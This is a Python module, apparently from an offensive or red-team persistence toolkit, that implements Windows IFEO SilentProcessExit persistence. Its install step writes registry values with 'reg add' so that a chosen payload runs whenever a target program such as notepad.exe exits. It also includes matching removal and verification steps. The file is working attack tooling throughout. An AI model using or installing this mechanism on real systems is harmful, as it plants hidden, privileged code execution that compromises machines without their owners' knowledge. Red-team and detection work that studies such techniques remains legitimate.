"""Windows IFEO SilentProcessExit persistence."""

from __future__ import annotations

import re
from typing import Dict, List

from ..base import SairentoTechnique, name_param, no_quotes_newlines, payload_param, require_regex
from ...core.models import Param, ShellStep, Step

IFEO_KEY = r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options"
TARGET_RE = r"^[A-Za-z0-9][A-Za-z0-9._-]*\.exe$"


class SilentProcessExitTechnique(SairentoTechnique):
    id = "win-silentprocessexit"
    name = "IFEO SilentProcessExit (HKLM)"
    platform = "windows"
    privilege = "admin"
    difficulty = 3
    summary = (
        "Registers a SilentProcessExit monitor under Image File Execution Options: whenever "
        "the target executable exits, Windows launches the monitor payload (runs in the "
        "target's user context). Unlike the IFEO Debugger trick it triggers on exit, not launch."
    )
    params = [
        name_param(),
        Param(
            "target",
            "Target executable",
            default="notepad.exe",
            help="Executable whose exit launches the payload, e.g. notepad.exe, cmd.exe",
            required=True,
            identity=True,
        ),
        payload_param(r"C:\Tools\payload.exe"),
    ]

    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        errors: List[str] = []
        require_regex(
            params,
            "target",
            TARGET_RE,
            "parameter 'target' must be a filename ending in .exe (letters, digits, . _ -)",
            errors,
        )
        errors.extend(no_quotes_newlines(params, ["payload"]))
        return errors

    def install_steps(self, ctx, params) -> List[Step]:
        target = params["target"].strip()
        payload = params["payload"]
        data = f'\\"{payload}\\"'
        key = f"{IFEO_KEY}\\{target}\\SilentProcessExit"
        return [
            ShellStep(
                f'reg add "{key}" /v "MonitorProcess" /t REG_SZ /d "{data}" /f',
                "Set SilentProcessExit MonitorProcess",
            ),
            ShellStep(
                f'reg add "{key}" /v "ReportingMode" /t REG_DWORD /d 1 /f',
                "Set SilentProcessExit ReportingMode",
            ),
        ]

    def remove_steps(self, ctx, params) -> List[Step]:
        target = params["target"].strip()
        return [
            ShellStep(
                f'reg delete "{IFEO_KEY}\\{target}\\SilentProcessExit" /f >nul 2>&1',
                "Delete SilentProcessExit key",
                ignore_error=True,
            )
        ]

    def verify_steps(self, ctx, params) -> List[Step]:
        target = params["target"].strip()
        return [
            ShellStep(
                f'reg query "{IFEO_KEY}\\{target}\\SilentProcessExit" /v "MonitorProcess" >nul 2>&1',
                "Query SilentProcessExit MonitorProcess",
            )
        ]